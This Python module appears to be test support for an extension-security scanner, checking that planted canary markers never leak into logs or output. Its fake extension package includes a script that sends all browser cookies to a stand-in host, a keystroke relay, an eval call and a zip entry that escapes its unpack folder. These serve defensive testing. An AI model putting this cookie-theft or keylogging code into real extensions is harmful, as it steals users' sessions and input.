"""Markers a scan must never write, and what to look for them in.

Each marker is a word that appears nowhere else. A package, an upload, a store
listing, a request and the settings carry them: names, file names, a folder,
a URL and its query, manifest values, script text, a token, a setting's value,
an exception's message and a visitor's address. ``watching()`` keeps every log
record made meanwhile, standard output, standard error and every warning;
``leaks()`` lists each place a marker reached.
"""

import contextlib
import io
import json
import logging
import warnings
import zipfile
from dataclasses import dataclass, field
from typing import Iterable, Iterator, List, Tuple

from extension_shield.utils import log_safety

MARK = {
    "name": "cnrynamen7q1",
    "description": "cnrydescd2v5",
    "key": "cnrykeyk3x9",
    "value": "cnryvalv8m2",
    "permission": "cnrypermp4w",
    "host": "cnryhosth6j3",
    "query": "cnryqueryq9e1",
    "worker": "cnrybgb2r6",
    "file": "cnryfilef5t1",
    "script": "cnryscripts3c7",
    "upload": "cnryuploadu1n4",
    "storage": "cnrystores9d3",
    "title": "cnrytitlet8b5",
    "developer": "cnrydevd4x6",
    "token": "cnrytokent4k8",
    "setting": "cnrysettingf6r2",
    "message": "cnrymessagem5z8",
    "request": "cnryrequestr3p0",
}
ADDRESS = "203.0.113.77"
STORE_IDS = ("abcdefghijklmnopabcdefghijklmnop", "ponmlkjihgfedcbaponmlkjihgfedcba")
SITE = f"https://{MARK['host']}.example"


def marked_manifest() -> dict:
    return {
        "manifest_version": 3,
        "name": f"Notes {MARK['name']}",
        "version": "1.0.0",
        "description": f"Keeps notes {MARK['description']}.",
        "homepage_url": f"{SITE}/home?{MARK['query']}=1",
        MARK["key"]: MARK["value"],
        "permissions": ["tabs", "cookies", "storage", MARK["permission"]],
        "host_permissions": ["<all_urls>", f"{SITE}/*"],
        "background": {"service_worker": f"{MARK['worker']}.js"},
        "content_scripts": [{"matches": [f"{SITE}/*"], "js": [f"{MARK['file']}.js"]}],
    }


def _archive(entries: Iterable[Tuple[str, str]]) -> bytes:
    data = io.BytesIO()
    with zipfile.ZipFile(data, "w") as archive:
        for name, text in entries:
            archive.writestr(name, text)
    return data.getvalue()


def marked_package() -> bytes:
    """A package whose names, values, URLs and script text are markers."""
    return _archive(
        [
            ("manifest.json", json.dumps(marked_manifest())),
            (
                f"{MARK['worker']}.js",
                "chrome.cookies.getAll({}, function (c) { "
                f'fetch("{SITE}/c?{MARK["query"]}=1", {{method: "POST", body: JSON.stringify(c)}}); }});\n'
                f'var label = "{MARK["script"]}";\n',
            ),
            (
                f"{MARK['file']}.js",
                'document.addEventListener("keydown", function (e) '
                "{ chrome.runtime.sendMessage({ key: e.key }); });\n"
                f'eval("{MARK["script"]}");\n',
            ),
        ]
    )


def not_an_archive() -> bytes:
    return b"PK\x03\x04 not an archive " + MARK["script"].encode()


def unreadable_manifest() -> bytes:
    return _archive([("manifest.json", '{"name": "' + MARK["name"] + '", "permissions": [')])


def escaping_entry() -> bytes:
    """A package with an entry whose name leaves the folder it is unpacked into."""
    return _archive(
        [
            ("manifest.json", json.dumps(marked_manifest())),
            (f"../../{MARK['file']}.js", f'var label = "{MARK["script"]}";'),
        ]
    )


LISTING = f"""<html><body>
<h1>{MARK['title']} Notes</h1>
<div>Offered by</div><div>{MARK['developer']} Labs</div>
<a href="{SITE}/site?{MARK['query']}=1">Website</a>
<details><summary>Email</summary><div>{MARK['developer']}@{MARK['host']}.example</div></details>
<div>12,345 users</div>
</body></html>"""


# --- what a scan wrote ---------------------------------------------------------------

_STANDARD = set(vars(logging.LogRecord("", 0, "", 0, "", None, None))) | {"message", "asctime"}


def ours(name: str) -> bool:
    return name == log_safety.PACKAGE or name.startswith(log_safety.PACKAGE + ".")


def service_level(name: str) -> int:
    """The level a library's records are written from when the service runs."""
    return logging.INFO if name == "uvicorn" or name.startswith("uvicorn.") else logging.WARNING


@dataclass
class Seen:
    records: List[logging.LogRecord] = field(default_factory=list)
    stdout: str = ""
    stderr: str = ""
    warned: List[str] = field(default_factory=list)

    def lines(self, text: str) -> List[logging.LogRecord]:
        return [r for r in self.records if text in r.getMessage()]


def record_text(record: logging.LogRecord) -> str:
    """Everything a record carries to a handler or an error reporter.

    A record of this package's own carries its message, its arguments and any
    extra field, at every level; its exception is written as the package's
    handler writes it. A library's record is written as Python writes a record
    nobody handles, exception text included.
    """
    if ours(record.name):
        parts = [str(record.msg), record.getMessage(), repr(record.args)]
        parts += [f"{k}={v!r}" for k, v in vars(record).items() if k not in _STANDARD]
        if record.exc_info and record.exc_info[1] is not None:
            parts.append(log_safety.traceback_text(record.exc_info[1], record.exc_info[2]))
        return "\n".join(parts)
    copy = logging.makeLogRecord(vars(record))
    if record.exc_info and not record.exc_text:
        copy.exc_text = None
    return logging.Formatter("%(message)s").format(copy)


def checked(record: logging.LogRecord) -> bool:
    """This package's records at every level; a library's from the service's level up."""
    return ours(record.name) or record.levelno >= service_level(record.name)


def leaks(seen: Seen, forbidden: Iterable[str]) -> List[str]:
    """Each place a forbidden word reached: a record, an output or a warning."""
    forbidden = [word for word in forbidden if word]
    found = []
    for record in seen.records:
        if not checked(record):
            continue
        text = record_text(record)
        found += [f"{record.name}:{record.levelname}:{w}" for w in forbidden if w in text]
    for where, text in (("stdout", seen.stdout), ("stderr", seen.stderr)):
        found += [f"{where}:{w}" for w in forbidden if w in text]
    for text in seen.warned:
        found += [f"warning:{w}" for w in forbidden if w in text]
    return found


def below_service_level(seen: Seen, forbidden: Iterable[str]) -> List[str]:
    """Libraries' records below the level the service writes them from that hold a word."""
    forbidden = [word for word in forbidden if word]
    return [
        f"{r.name}:{r.levelname}:{w}"
        for r in seen.records
        if not checked(r)
        for w in forbidden
        if w in logging.Formatter("%(message)s").format(logging.makeLogRecord(vars(r)))
    ]


@contextlib.contextmanager
def watching() -> Iterator[Seen]:
    """Every log record at every level, both outputs and every warning, meanwhile."""
    seen = Seen()

    class Keep(logging.Handler):
        def emit(self, record):
            seen.records.append(record)

    log_safety.configure()
    root, keep = logging.getLogger(), Keep(level=logging.DEBUG)
    level = root.level
    root.setLevel(logging.DEBUG)
    root.addHandler(keep)
    out, err = io.StringIO(), io.StringIO()
    try:
        with warnings.catch_warnings(record=True) as caught:
            warnings.simplefilter("always")
            with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
                yield seen
    finally:
        root.removeHandler(keep)
        root.setLevel(level)
        seen.stdout, seen.stderr = out.getvalue(), err.getvalue()
        seen.warned = [f"{w.category.__name__}: {w.message}" for w in caught]
